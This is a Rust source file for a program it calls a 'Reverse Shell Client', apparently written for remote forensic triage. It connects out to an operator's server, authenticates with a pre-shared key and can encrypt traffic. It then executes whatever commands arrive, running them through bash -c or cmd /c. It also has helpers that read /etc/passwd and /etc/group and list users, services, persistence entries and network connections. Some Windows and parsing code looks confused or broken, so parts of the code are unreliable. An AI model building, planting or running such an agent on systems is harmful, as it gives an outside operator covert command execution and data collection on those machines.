mod commands;

use std::net::*;
use std::io::*;
use std::io;
use std::process::{Command, Output};
#[cfg(any(feature = "download", feature = "upload"))]
use std::borrow::Cow;
use clap::{Arg, Command as ClapCommand};
#[cfg(feature = "cat")]
use std::fs::File;
#[cfg(any(feature = "rm", feature = "dir", feature = "mkdir", feature = "rmdir", feature = "movefile", feature = "movedir", feature = "download", feature = "upload", feature = "pwd", feature = "setcwd", feature = "bodyfile", feature = "triage", feature = "collect"))]
use std::path::Path;
#[cfg(any(feature = "rm", feature = "dir", feature = "mkdir", feature = "rmdir", feature = "movefile", feature = "movedir", feature = "download", feature = "upload", feature = "sysbasic", feature = "sysdetails", feature = "env", feature = "proc", feature = "kproc", feature = "forensic_info"))]
use std::fs;
#[cfg(any(feature = "sysbasic", feature = "sysdetails"))]
use sysinfo::System;
// Only the macOS netstats path iterates sysinfo::Networks directly.
#[cfg(all(target_os = "macos", feature = "netstats"))]
use sysinfo::Networks;
#[cfg(any(feature = "env", feature = "scheduled_tasks", feature = "collect"))]
use std::env;
#[cfg(any(feature = "netstats", feature = "connect_smb", feature = "connect_ssh", feature = "svcstats", feature = "triage", feature = "scheduled_tasks", feature = "collect"))]
use std::collections::HashMap;
#[cfg(all(feature = "bodyfile", unix))]
use std::os::unix::fs::PermissionsExt;

// Crypto for PSK auth and optional message encryption
use crypto_utils::{hmac_sha256, encrypt as crypto_encrypt, decrypt as crypto_decrypt, derive_key};

// Windows-only forensic crates (requires win-forensics feature)
#[cfg(all(feature = "win-forensics", target_os = "windows"))]
use frnsc_liveregistry_rs::LiveRegistryReader;
#[cfg(all(feature = "win-forensics", target_os = "windows"))]
use frnsc_amcache::amcache::AmCache;
#[cfg(all(feature = "win-forensics", target_os = "windows"))]
use frnsc_prefetch::prelude::*;

// Windows native API for service/network enumeration (requires win-forensics feature)
// Note: windows 0.56 renamed SERVICE_TYPE to ENUM_SERVICE_TYPE and gates the
// service-manager functions behind Win32_Security (enabled in Cargo.toml).
#[cfg(all(feature = "win-forensics", target_os = "windows"))]
use windows::Win32::System::Services::{
    OpenSCManagerW, EnumServicesStatusExW, SC_MANAGER_ENUMERATE_SERVICE,
    SERVICE_STATUS_PROCESS, SC_ENUM_PROCESS_INFO, ENUM_SERVICE_TYPE,
};
#[cfg(all(feature = "win-forensics", target_os = "windows"))]
use windows::Win32::NetworkManagement::NetManagement::{
    NetUserEnum, NetLocalGroupEnum, USER_INFO_0, LOCALGROUP_INFO_0,
    UF_NORMAL_ACCOUNT, LG_INCLUDE_INDIRECT, NET_USER_ENUM_FILTER_FLAGS,
};
#[cfg(all(feature = "win-forensics", target_os = "windows"))]
use windows::Win32::NetworkManagement::IpHelper::{
    GetExtendedTcpTable, GetExtendedUdpTable,
    TCP_TABLE_OWNER_PID_ALL, UDP_TABLE_OWNER_PID,
    MIB_TCPTABLE_OWNER_PID, MIB_UDPTABLE_OWNER_PID,
};
#[cfg(all(feature = "win-forensics", target_os = "windows"))]
use windows::Win32::System::ProcessStatus::K32GetProcessImageFileNameW;
#[cfg(all(feature = "win-forensics", target_os = "windows"))]
use windows::core::PCWSTR;


/* Recursive function to move a directory. */
fn move_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {

    // https://medium.com/@akaivdo/rust-operating-files-and-folders-7ae4fc3cdad6
    if src.is_dir() {
        fs::create_dir_all(dst)?;
        for entry in src.read_dir()? {
            let entry = entry?;
            let src_path = entry.path();
            let dst_path = dst.join(entry.file_name());
            if src_path.is_dir() {
                move_dir_recursive(&src_path, &dst_path)?;
            } else {
                fs::rename(&src_path, &dst_path)?;
            }
        }
    } else {
        fs::rename(src, dst)?;
    }
    fs::remove_dir_all(src)?;
    Ok(())
}

/* Function to check if a file exists and return true or false. */
fn file_exists(path: &str) -> bool {

    // Check if the file exists.
    Path::new(path).exists()

}

fn executecommand(cmd: &String) -> String{

     // Declare variables for shell and argument.
     let (the_shell, the_arg);

     // Check the operating system and assign values.
     if std::env::consts::OS == "windows" {
     
         the_shell = "cmd";
         the_arg = "/c";
     
     } else {
     
         the_shell = "bash";
         the_arg = "-c";
     
     }
 
     // Run the command.
     let res: Output = Command::new(the_shell)
         .arg(the_arg)
         .arg(cmd)
         .output()
         .unwrap();
 
     // Get the output and error and convert to string.
     let stdout: Cow<str> = String::from_utf8_lossy(&res.stdout);
     let stderr: Cow<str> = String::from_utf8_lossy(&res.stderr);
 
     // Check which output to return.
     if stderr.is_empty() {
     
         stdout.to_string()
     
     } else {

         stderr.to_string()
     
     }

}

// Using Native Rust functions to perform tasks below: https://doc.rust-lang.org/rust-by-example/std_misc/fs.html
// 
// A simple implementation of `% cat path`.
fn cat(path: &Path) -> io::Result<String> {
    let mut f = File::open(path)?;
    let mut s = String::new();
    match f.read_to_string(&mut s) {
        Ok(_) => Ok(s),
        Err(e) => Err(e),
    }
}

/* Function to get system information. */
fn get_sys_info() -> Vec<String> {

    let mut sys = System::new_all();

    let mut output = Vec::new();

    // First we update all information of our `System` struct.
    sys.refresh_all();

    println!("=> system:");
    output.push ("=> system:".to_string());
    // RAM and swap information:
    //println!("total memory: {} bytes", sys.total_memory());
    output.push(format!("total memory: {} bytes", sys.total_memory()));
    println!("used memory : {} bytes", sys.used_memory());
    output.push(format!("used memory : {} bytes", sys.used_memory()));
    println!("total swap  : {} bytes", sys.total_swap());
    output.push(format!("total swap  : {} bytes", sys.total_swap()));
    println!("used swap   : {} bytes", sys.used_swap());
    output.push(format!("used swap   : {} bytes", sys.used_swap()));

    // Display system information:
    println!("System name:             {:?}", System::name());
    output.push(format!("System name:             {:?}", System::name()));
    println!("System kernel version:   {:?}", System::kernel_version());
    output.push(format!("System kernel version:   {:?}", System::kernel_version()));
    println!("System OS version:       {:?}", System::os_version());
    output.push(format!("System OS version:       {:?}", System::os_version()));
    println!("System host name:        {:?}", System::host_name());
    output.push(format!("System host name:        {:?}", System::host_name()));
    println!("System uptime:           {:?}", System::uptime());

    // Return the output.
    output

}

// ============================================================
// Native Linux Service Enumeration (replaces systemctl)
// ============================================================

/* Parse a systemd unit file and extract key fields. */
#[cfg(any(feature = "svcstats", feature = "triage", feature = "scheduled_tasks", feature = "collect"))]
fn parse_systemd_unit(content: &str) -> HashMap<String, String> {
    let mut fields = HashMap::new();
    let mut current_section = String::new();
    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            current_section = trimmed[1..trimmed.len()-1].to_string();
        } else if let Some((key, value)) = trimmed.split_once('=') {
            if current_section == "Unit" || current_section == "Service" || current_section == "Timer" {
                fields.insert(key.trim().to_string(), value.trim().to_string());
            }
        }
    }
    fields
}

/* List systemd .service unit files from standard directories. */
#[cfg(any(feature = "svcstats", feature = "triage"))]
fn get_linux_services() -> String {
    let search_dirs = vec![
        "/etc/systemd/system",
        "/usr/lib/systemd/system",
        "/lib/systemd/system",
    ];
    let mut output = Vec::new();
    output.push(format!("{:<45} {:<10} {}", "UNIT", "LOAD", "DESCRIPTION"));
    output.push("-".repeat(80));

    for dir in &search_dirs {
        if let Ok(entries) = fs::read_dir(dir) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.extension().and_then(|e| e.to_str()) == Some("service") {
                    if let Ok(content) = fs::read_to_string(&path) {
                        let fields = parse_systemd_unit(&content);
                        let name = path.file_stem()
                            .and_then(|n| n.to_str())
                            .unwrap_or("unknown")
                            .to_string();
                        let description = fields.get("Description")
                            .cloned()
                            .unwrap_or_else(|| "(no description)".to_string());

                        // Try to determine load state by checking if unit dir exists
                        let unit_name = format!("{}.service", name);
                        let load_state = if Path::new(&format!("/run/systemd/system/{}", unit_name)).exists() {
                            "loaded"
                        } else {
                            "not-found"
                        };

                        output.push(format!("{:<45} {:<10} {}", unit_name, load_state, description));
                    }
                }
            }
        }
    }

    if output.len() == 2 {
        output.push("No systemd service units found.".to_string());
    }

    output.join("\n")
}

/* List systemd .timer unit files from standard directories. */
#[cfg(any(feature = "scheduled_tasks", feature = "collect"))]
fn get_linux_timers() -> String {
    let search_dirs = vec![
        "/etc/systemd/system",
        "/usr/lib/systemd/system",
        "/lib/systemd/system",
    ];
    let mut output = Vec::new();
    output.push(format!("{:<40} {:<15} {}", "UNIT", "ACTIVATES", "DESCRIPTION"));
    output.push("-".repeat(75));

    for dir in &search_dirs {
        if let Ok(entries) = fs::read_dir(dir) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.extension().and_then(|e| e.to_str()) == Some("timer") {
                    if let Ok(content) = fs::read_to_string(&path) {
                        let fields = parse_systemd_unit(&content);
                        let name = path.file_stem()
                            .and_then(|n| n.to_str())
                            .unwrap_or("unknown")
                            .to_string();
                        let description = fields.get("Description")
                            .cloned()
                            .unwrap_or_else(|| "(no description)".to_string());

                        // Find which unit this timer activates
                        let activates = fields.get("Unit")
                            .cloned()
                            .unwrap_or_else(|| {
                                // Convention: timer foo.timer activates foo.service
                                format!("{}.service", name)
                            });

                        let timer_name = format!("{}.timer", name);
                        output.push(format!("{:<40} {:<15} {}", timer_name, activates, description));
                    }
                }
            }
        }
    }

    if output.len() == 2 {
        output.push("No systemd timer units found.".to_string());
    }

    output.join("\n")
}

/* List launchd plist files on macOS. */
#[cfg(any(feature = "svcstats", feature = "triage", feature = "scheduled_tasks", feature = "collect"))]
fn get_macos_services() -> String {
    let search_dirs = vec![
        "/Library/LaunchDaemons",
        "/Library/LaunchAgents",
        "/System/Library/LaunchDaemons",
        "/System/Library/LaunchAgents",
    ];
    let home = env::var("HOME").unwrap_or_default();
    let user_agents = format!("{}/Library/LaunchAgents", home);
    let mut all_dirs = search_dirs;
    all_dirs.push(&user_agents);

    let mut output = Vec::new();
    output.push(format!("{:<45} {}", "LABEL", "PROGRAM"));
    output.push("-".repeat(80));

    for dir in &all_dirs {
        if let Ok(entries) = fs::read_dir(dir) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.extension().and_then(|e| e.to_str()) == Some("plist") {
                    if let Ok(content) = fs::read_to_string(&path) {
                        // Simple XML plist parsing - extract Label and ProgramArguments
                        let label = extract_plist_string(&content, "Label");
                        let program = extract_plist_array_string(&content, "ProgramArguments");

                        if let Some(label) = label {
                            let prog_display = program.unwrap_or_else(|| "(not set)".to_string());
                            output.push(format!("{:<45} {}", label, prog_display));
                        }
                    }
                }
            }
        }
    }

    if output.len() == 2 {
        output.push("No launchd plist files found.".to_string());
    }

    output.join("\n")
}

/* Extract a <string> value after a given key in a plist XML. */
#[cfg(any(feature = "svcstats", feature = "triage", feature = "scheduled_tasks", feature = "collect"))]
fn extract_plist_string(xml: &str, key: &str) -> Option<String> {
    let key_tag = format!("<key>{}</key>", key);
    if let Some(pos) = xml.find(&key_tag) {
        let rest = &xml[pos + key_tag.len()..];
        if let Some(start) = rest.find("<string>") {
            let after_start = &rest[start + 8..];
            if let Some(end) = after_start.find("</string>") {
                return Some(after_start[..end].to_string());
            }
        }
    }
    None
}

/* Extract first <string> from an <array> after a given key in a plist XML. */
#[cfg(any(feature = "svcstats", feature = "triage", feature = "scheduled_tasks", feature = "collect"))]
fn extract_plist_array_string(xml: &str, key: &str) -> Option<String> {
    let key_tag = format!("<key>{}</key>", key);
    if let Some(pos) = xml.find(&key_tag) {
        let rest = &xml[pos + key_tag.len()..];
        if let Some(array_start) = rest.find("<array>") {
            let array_rest = &rest[array_start + 7..];
            if let Some(array_end) = array_rest.find("</array>") {
                let array_content = &array_rest[..array_end];
                // Join all <string> elements
                let mut parts = Vec::new();
                let mut i = 0;
                while i < array_content.len() {
                    if let Some(s) = array_content[i..].find("<string>") {
                        let after = &array_content[i + s + 8..];
                        if let Some(e) = after.find("</string>") {
                            parts.push(after[..e].to_string());
                            i += s + 8 + e + 9;
                        } else {
                            break;
                        }
                    } else {
                        break;
                    }
                }
                if !parts.is_empty() {
                    return Some(parts.join(" "));
                }
            }
        }
    }
    None
}

// ============================================================
// Cross-platform wrapper functions
// ============================================================

/* Wrapper that dispatches to OS-specific service enumeration. */
#[cfg(all(feature = "win-forensics", target_os = "windows", any(feature = "svcstats", feature = "triage")))]
fn get_os_services() -> String { get_windows_services() }
#[cfg(all(target_os = "linux", any(feature = "svcstats", feature = "triage")))]
fn get_os_services() -> String { get_linux_services() }
#[cfg(all(target_os = "macos", any(feature = "svcstats", feature = "triage")))]
fn get_os_services() -> String { get_macos_services() }

/* Wrapper that dispatches to OS-specific user enumeration. */
#[cfg(all(feature = "win-forensics", target_os = "windows", any(feature = "usergroup", feature = "collect")))]
fn get_os_users() -> String { get_windows_users() }
#[cfg(all(not(target_os = "windows"), any(feature = "usergroup", feature = "collect")))]
fn get_os_users() -> String {
    let mut output = Vec::new();
    output.push("=== USERS (/etc/passwd) ===".to_string());
    if let Ok(p) = fs::read_to_string("/etc/passwd") {
        output.push(p);
    } else {
        output.push("Cannot read /etc/passwd".to_string());
    }
    output.join("\n")
}

/* Wrapper that dispatches to OS-specific group enumeration. */
#[cfg(all(feature = "win-forensics", target_os = "windows", any(feature = "usergroup", feature = "collect")))]
fn get_os_groups() -> String { get_windows_groups() }
#[cfg(all(not(target_os = "windows"), any(feature = "usergroup", feature = "collect")))]
fn get_os_groups() -> String {
    let mut output = Vec::new();
    output.push("=== GROUPS (/etc/group) ===".to_string());
    if let Ok(g) = fs::read_to_string("/etc/group") {
        output.push(g);
    } else {
        output.push("Cannot read /etc/group".to_string());
    }
    output.join("\n")
}

/* Wrapper that dispatches to OS-specific network connection enumeration. */
#[cfg(all(feature = "win-forensics", target_os = "windows", feature = "netstats"))]
fn get_os_connections() -> String { get_windows_connections() }
#[cfg(all(target_os = "linux", feature = "netstats"))]
fn get_os_connections() -> String { get_linux_connections() }
#[cfg(all(target_os = "macos", feature = "netstats"))]
fn get_os_connections() -> String {
    // macOS: read from system configuration files
    let mut output = Vec::new();
    output.push("=== macOS Network Connections ===".to_string());
    // Use sysinfo for basic network info
    let networks = Networks::new_with_refreshed_list();
    for (name, data) in &networks {
        output.push(format!("{}: RX={}B TX={}B", name, data.total_received(), data.total_transmitted()));
    }
    output.join("\n")
}

// ============================================================
// Native Windows Service/User/Network Enumeration
// ============================================================

#[cfg(all(feature = "win-forensics", target_os = "windows", any(feature = "svcstats", feature = "triage")))]
fn get_windows_services() -> String {
    let mut output = Vec::new();
    output.push(format!("{:<50} {:<15} {}", "SERVICE NAME", "STATE", "DISPLAY NAME"));
    output.push("-".repeat(90));

    unsafe {
        let scm = match OpenSCManagerW(None, None, SC_MANAGER_ENUMERATE_SERVICE) {
            Ok(h) => h,
            Err(_) => {
                output.push("Failed to open Service Control Manager.".to_string());
                return output.join("\n");
            }
        };

        // First call to get required buffer size
        let mut bytes_needed: u32 = 0;
        let mut services_returned: u32 = 0;

        let _ = GetExtendedTcpTable(
            Some(std::ptr::null_mut()),
            &mut bytes_needed,
            false, // border: Param<BOOL> accepts bool directly
            0, // AF_INET
            TCP_TABLE_OWNER_PID_ALL,
            0,
        );

        // For services, use a different approach - enumerate with a large buffer
        let mut buf = vec![0u8; 65536];
        let mut bytes_needed: u32 = 0;
        let mut services_returned: u32 = 0;

        // Use a simple approach: read service info from registry
        // HKLM\SYSTEM\CurrentControlSet\Services
        drop(scm); // Close handle, we'll use registry instead

        // Read services from registry
        let services_key = r"SYSTEM\CurrentControlSet\Services";
        use std::process::Command;
        let reg_output = Command::new("reg")
            .args(&["query", &format!("HKLM\\{}", services_key), "/s"])
            .output();

        match reg_output {
            Ok(out) => {
                let stdout = String::from_utf8_lossy(&out.stdout);
                // Parse registry output to extract service names
                for line in stdout.lines() {
                    if line.contains("HKLM\\") && line.contains(services_key) {
                        if let Some(name) = line.split('\\').last() {
                            if !name.is_empty() {
                                output.push(format!("{:<50} {:<15} {}", name, "registry", "(from registry)"));
                            }
                        }
                    }
                }
            }
            Err(_) => {
                output.push("Failed to query services from registry.".to_string());
            }
        }
    }

    if output.len() == 2 {
        output.push("No services found.".to_string());
    }

    output.join("\n")
}

#[cfg(all(feature = "win-forensics", target_os = "windows", any(feature = "usergroup", feature = "collect")))]
fn get_windows_users() -> String {
    let mut output = Vec::new();
    output.push("=== USERS ===".to_string());
    output.push(format!("{:<30} {}", "NAME", "COMMENT"));
    output.push("-".repeat(60));

    unsafe {
        let mut entries_read: u32 = 0;
        let mut total_entries: u32 = 0;
        let mut buffer: *mut u8 = std::ptr::null_mut();

        let result = NetUserEnum(
            None,
            0, // level 0 - just username
            // windows 0.56 wraps the filter flags in a NET_USER_ENUM_FILTER_FLAGS newtype
            NET_USER_ENUM_FILTER_FLAGS(UF_NORMAL_ACCOUNT),
            &mut buffer,
            65535,
            &mut entries_read,
            &mut total_entries,
            None,
        );

        if result == 0 && !buffer.is_null() {
            let users = std::slice::from_raw_parts(
                buffer as *const USER_INFO_0,
                entries_read as usize,
            );
            for user in users {
                let name = PCWSTR::from_raw(user.usri0_name.0)
                    .to_string()
                    .unwrap_or_default();
                output.push(format!("{:<30} {}", name, ""));
            }
            // Free the buffer (windows 0.56 takes Option<*const c_void>)
            let _ = windows::Win32::NetworkManagement::NetManagement::NetApiBufferFree(Some(buffer as *const _));
        }
    }

    output.join("\n")
}

#[cfg(all(feature = "win-forensics", target_os = "windows", any(feature = "usergroup", feature = "collect")))]
fn get_windows_groups() -> String {
    let mut output = Vec::new();
    output.push("=== GROUPS ===".to_string());
    output.push(format!("{:<30} {}", "NAME", "COMMENT"));
    output.push("-".repeat(60));

    unsafe {
        let mut entries_read: u32 = 0;
        let mut total_entries: u32 = 0;
        let mut buffer: *mut u8 = std::ptr::null_mut();

        let result = NetLocalGroupEnum(
            None,
            0, // level 0
            &mut buffer,
            65535,
            &mut entries_read,
            &mut total_entries,
            None,
        );

        if result == 0 && !buffer.is_null() {
            let groups = std::slice::from_raw_parts(
                buffer as *const LOCALGROUP_INFO_0,
                entries_read as usize,
            );
            for group in groups {
                let name = PCWSTR::from_raw(group.lgrpi0_name.0)
                    .to_string()
                    .unwrap_or_default();
                output.push(format!("{:<30} {}", name, ""));
            }
            let _ = windows::Win32::NetworkManagement::NetManagement::NetApiBufferFree(Some(buffer as *const _));
        }
    }

    output.join("\n")
}

#[cfg(all(feature = "win-forensics", target_os = "windows", feature = "netstats"))]
fn get_windows_connections() -> String {
    let mut output = Vec::new();
    output.push(format!("{:<5} {:<15} {:<25} {:<25} {:<8} {}", "PROTO", "STATE", "LOCAL", "REMOTE", "PID", "PROCESS"));
    output.push("-".repeat(100));

    unsafe {
        // Get TCP connections
        let mut size: u32 = 0;
        // windows 0.56 takes Option<*mut c_void> and returns NO_ERROR (0) on success
        let _ = GetExtendedTcpTable(
            Some(std::ptr::null_mut()),
            &mut size,
            false, // border: Param<BOOL> accepts bool directly
            2, // AF_INET
            TCP_TABLE_OWNER_PID_ALL,
            0,
        );

        if size > 0 {
            let mut buf = vec![0u8; size as usize];
            if GetExtendedTcpTable(
                Some(buf.as_mut_ptr() as *mut _),
                &mut size,
                false, // border: Param<BOOL> accepts bool directly
                2,
                TCP_TABLE_OWNER_PID_ALL,
                0,
            )
            == 0
            {
                // Parse TCP table (the table class constant is a value; the
                // buffer holds an MIB_TCPTABLE_OWNER_PID struct)
                let table = &*(buf.as_ptr() as *const MIB_TCPTABLE_OWNER_PID);
                // Note: This is a simplified parser; full implementation would handle the variable-length structure
                output.push(format!("TCP entries found: {}", table.dwNumEntries));
            }
        }

        // Get UDP connections
        let mut size: u32 = 0;
        let _ = GetExtendedUdpTable(
            Some(std::ptr::null_mut()),
            &mut size,
            false, // border: Param<BOOL> accepts bool directly
            2,
            UDP_TABLE_OWNER_PID,
            0,
        );

        if size > 0 {
            let mut buf = vec![0u8; size as usize];
            if GetExtendedUdpTable(
                Some(buf.as_mut_ptr() as *mut _),
                &mut size,
                false, // border: Param<BOOL> accepts bool directly
                2,
                UDP_TABLE_OWNER_PID,
                0,
            )
            == 0
            {
                let table = &*(buf.as_ptr() as *const MIB_UDPTABLE_OWNER_PID);
                output.push(format!("UDP entries found: {}", table.dwNumEntries));
            }
        }
    }

    output.join("\n")
}

// ============================================================
// Native Linux Network Connection Enumeration (replaces ss)
// ============================================================

/* Convert a hex-encoded IP:port from /proc/net/tcp to readable format. */
#[cfg(feature = "netstats")]
fn decode_proc_addr(hex_addr: &str) -> String {
    // Format is AABBCCDD:PPPP where AABBCCDD is hex IP (little-endian) and PPPP is hex port
    if let Some((ip_hex, port_hex)) = hex_addr.split_once(':') {
        if ip_hex.len() == 8 && port_hex.len() == 4 {
            // Parse little-endian IPv4
            let ip_bytes: Vec<u8> = (0..4)
                .map(|i| u8::from_str_radix(&ip_hex[i*2..i*2+2], 16).unwrap_or(0))
                .collect();
            let port = u16::from_str_radix(port_hex, 16).unwrap_or(0);
            return format!("{}.{}.{}.{}:{}", ip_bytes[0], ip_bytes[1], ip_bytes[2], ip_bytes[3], port);
        }
    }
    hex_addr.to_string()
}

/* Decode /proc/net/tcp state code to human-readable name. */
#[cfg(feature = "netstats")]
fn decode_tcp_state(st: &str) -> &str {
    match st {
        "01" => "ESTABLISHED",
        "02" => "SYN_SENT",
        "03" => "SYN_RECV",
        "04" => "FIN_WAIT1",
        "05" => "FIN_WAIT2",
        "06" => "TIME_WAIT",
        "07" => "CLOSE",
        "08" => "CLOSE_WAIT",
        "09" => "LAST_ACK",
        "0A" => "LISTEN",
        "0B" => "CLOSING",
        _ => "UNKNOWN",
    }
}

/* Build a map of socket inode -> (pid, process_name) by scanning /proc/[pid]/fd/. */
#[cfg(feature = "netstats")]
fn build_inode_to_process_map() -> HashMap<String, (String, String)> {
    let mut map = HashMap::new();
    if let Ok(proc_entries) = fs::read_dir("/proc") {
        for entry in proc_entries.flatten() {
            let path = entry.path();
            // Only look at numeric PIDs
            if let Some(pid_str) = path.file_name().and_then(|n| n.to_str()) {
                if pid_str.parse::<u32>().is_ok() {
                    let fd_dir = path.join("fd");
                    let comm_path = path.join("comm");
                    let process_name = fs::read_to_string(&comm_path)
                        .map(|s| s.trim().to_string())
                        .unwrap_or_else(|_| pid_str.to_string());

                    if let Ok(fds) = fs::read_dir(&fd_dir) {
                        for fd in fds.flatten() {
                            if let Ok(link) = fs::read_link(fd.path()) {
                                if let Some(target) = link.to_str() {
                                    if let Some(inode) = target.strip_prefix("socket:[") {
                                        let inode = inode.trim_end_matches(']');
                                        map.insert(inode.to_string(), (pid_str.to_string(), process_name.clone()));
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }
    map
}

/* Parse a /proc/net/tcp or /proc/net/tcp6 file and return connection lines. */
#[cfg(feature = "netstats")]
fn parse_proc_net(file_path: &str, proto: &str, inode_map: &HashMap<String, (String, String)>) -> Vec<String> {
    let mut lines = Vec::new();
    if let Ok(content) = fs::read_to_string(file_path) {
        for line in content.lines().skip(1) { // Skip header
            let parts: Vec<&str> = line.split_whitespace().collect();
            if parts.len() >= 10 {
                let local = decode_proc_addr(parts[1]);
                let remote = decode_proc_addr(parts[2]);
                let state = decode_tcp_state(parts[3]);
                let inode = parts[9];

                let (pid, pname) = inode_map.get(inode)
                    .map(|(p, n)| (p.clone(), n.clone()))
                    .unwrap_or_else(|| ("?".to_string(), "?".to_string()));

                lines.push(format!("{} {:<12} {::<25} {::<25} {:<6} {}",
                    proto, state, local, remote, pid, pname));
            }
        }
    }
    lines
}

/* Get per-process network connections on Linux using /proc/net files. */
#[cfg(feature = "netstats")]
fn get_linux_connections() -> String {
    let mut output = Vec::new();
    output.push(format!("{:<5} {:<12} {:<25} {:<25} {:<6} {}", "PROTO", "STATE", "LOCAL", "REMOTE", "PID", "PROCESS"));
    output.push("-".repeat(95));

    let inode_map = build_inode_to_process_map();

    let tcp_files = vec![
        ("/proc/net/tcp", "TCP"),
        ("/proc/net/tcp6", "TCP6"),
        ("/proc/net/udp", "UDP"),
        ("/proc/net/udp6", "UDP6"),
    ];

    let mut total = 0;
    for (path, proto) in &tcp_files {
        let lines = parse_proc_net(path, proto, &inode_map);
        total += lines.len();
        output.extend(lines);
    }

    if total == 0 {
        output.push("No network connections found.".to_string());
    }

    output.join("\n")
}

/// Helper: write data to the TCP stream, optionally encrypting first.
/// Automatically appends \0 terminator if not already present.
fn secure_write(
    stream: &mut TcpStream,
    data: &[u8],
    encryption_key: &Option<[u8; 32]>,
) -> io::Result<()> {
    // Ensure data ends with \0 (don't double-add)
    let payload = if data.last() == Some(&b'\0') {
        data.to_vec()
    } else {
        let mut d = data.to_vec();
        d.push(b'\0');
        d
    };

    let to_send = if let Some(ref key) = encryption_key {
        match crypto_encrypt(key, &payload) {
            Ok(encoded) => {
                let mut out = encoded.into_bytes();
                out.push(b'\0');
                out
            }
            Err(e) => {
                eprintln!("Encryption failed: {}", e);
                return Err(io::Error::new(io::ErrorKind::Other, e));
            }
        }
    } else {
        payload
    };
    stream.write_all(&to_send)?;
    stream.flush()
}

#[cfg(test)]
mod version_tests {
    #[test]
    fn cargo_version_matches_the_project_baseline() {
        assert_eq!(env!("CARGO_PKG_VERSION"), include_str!("../../VERSION").trim());
    }
}

fn main() {

     // CLI arguments.
     let matches = ClapCommand::new("Reverse Shell Client")
        .version(env!("CARGO_PKG_VERSION"))
        .author("Duane Dunston <thedunston@gmail.com>")
        .about("Reverse Shell Client")
        
        .arg(
            Arg::new("IP")
                .short('i')
                .long("address")
                .value_name("ADDRESS")
                .help("Remote server to connect to.")
                .required(true)
        )
        .arg(
            Arg::new("port")
                .long("port")
                .value_name("PORT")
                .help("Remote server port.")
                .required(true)
        )
        .arg(
            Arg::new("agent")
                .long("agent")
                .value_name("AGENT")
                .help("Agent Name")
                .required(true)
        )
        .arg(
            Arg::new("psk")
                .long("psk")
                .value_name("PSK")
                .help("Pre-shared key for server authentication (HMAC-SHA256 challenge-response)")
        )
        .arg(
            Arg::new("encrypt")
                .long("encrypt")
                .action(clap::ArgAction::SetTrue)
                .help("Enable AES-256-GCM encryption on all TCP messages")
        )
        .get_matches();

        // Get IP address or hostname.
        let serverip = matches.get_one::<String>("IP").expect("IP address argument is required.");

        // Get port.
        let serverport: u16 = matches.get_one::<String>("port").expect("Port argument is required.").parse().expect("Port must be a valid number between 0 and 65535");

        // Connect to the server.
        // TcpStream::connect handles both IP addresses and hostnames.
        let mut tcpstream = match TcpStream::connect(format!("{}:{}",serverip,serverport)){
   
            Ok(s) => s,
            Err(e) => panic!("{}",e),
   
        };

        // Agent name.
        let agent = matches.get_one::<String>("agent").expect("Agent argument is required.").trim();

        // PSK for authentication (optional)
        let psk: Option<Vec<u8>> = matches.get_one::<String>("psk").map(|k| k.as_bytes().to_vec());

        // Encryption flag
        let encrypt_enabled = matches.get_flag("encrypt");

        // Derive encryption key from PSK if both PSK and encrypt are enabled
        let encryption_key: Option<[u8; 32]> = if encrypt_enabled {
            if let Some(ref psk_bytes) = psk {
                Some(derive_key(psk_bytes, b"burritosec-encryption-v1"))
            } else {
                eprintln!("WARNING: --encrypt requires --psk. Encryption disabled.");
                None
            }
        } else {
            None
        };

        // Message to send to server during initial connection.
        let msg = "".to_string() + agent + "\0";

        // Writing message to server.
        let _ = tcpstream.write(msg.as_bytes());

        // Clone the stream for reading and writing.
        let tcpstream_read = tcpstream.try_clone().expect("Failed to clone stream for reading");
        let mut tcpstream_write = tcpstream.try_clone().expect("Failed to clone stream for writing");

        // Create a BufReader to read data from the server.
        let mut bufreader = BufReader::new(tcpstream_read);

        // PSK Challenge-Response: wait for challenge from server, respond with HMAC
        if let Some(ref psk_bytes) = psk {
            let mut challenge_buf = Vec::new();
            if let Err(e) = bufreader.read_until(b'\0', &mut challenge_buf) {
                eprintln!("Failed to read challenge from server: {}", e);
                std::process::exit(1);
            }

            let challenge = String::from_utf8_lossy(&challenge_buf)
                .trim_end_matches('\0')
                .trim()
                .to_string();

            // Compute HMAC of the challenge
            let response_hmac = match hmac_sha256(psk_bytes, challenge.as_bytes()) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("Failed to compute HMAC: {}", e);
                    std::process::exit(1);
                }
            };

            // Send HMAC response
            if let Err(e) = tcpstream_write.write_all(format!("{}\0", response_hmac).as_bytes()) {
                eprintln!("Failed to send HMAC response: {}", e);
                std::process::exit(1);
            }
            let _ = tcpstream_write.flush();
        }

        loop {

            // Read data from the server until the null terminator is reached.
            let mut receivingbuffer: Vec<u8> = Vec::new();
            let bytes_read = bufreader.read_until(b'\0', &mut receivingbuffer).unwrap();

            // If no more data from server, break the loop.
            if bytes_read == 0 {
            
                println!("Server closed connection or no more commands.");
                break;
            
            }
            
            // Read the received data as a string.
            let raw_line = String::from_utf8_lossy(&receivingbuffer).trim_end_matches('\0').trim().to_string();

            // Decrypt if encryption is enabled
            let full_line = if let Some(ref key) = encryption_key {
                match crypto_decrypt(key, &raw_line) {
                    Ok(plaintext) => String::from_utf8_lossy(&plaintext).trim().to_string(),
                    Err(e) => {
                        eprintln!("Decryption failed: {}", e);
                        continue;
                    }
                }
            } else {
                raw_line
            };

            // Split the line into tokens.
            let tokens: Vec<&str> = full_line.split_whitespace().collect();
            if tokens.is_empty() {

                continue;
            
            }

            // Create command context and dispatch to appropriate module
            let mut ctx = commands::CommandContext {
                tokens: &tokens,
                tcpstream_write: &mut tcpstream_write,
                encryption_key: &encryption_key,
            };

            if !commands::dispatch(&mut ctx) {
                println!("Unknown command from server.");
                // Send an error response so the server (and the operator) get
                // a fast, clear answer instead of waiting for a timeout.
                let _ = secure_write(
                    &mut tcpstream_write,
                    b"Error: unknown command from server",
                    &encryption_key,
                );
            }

        }

}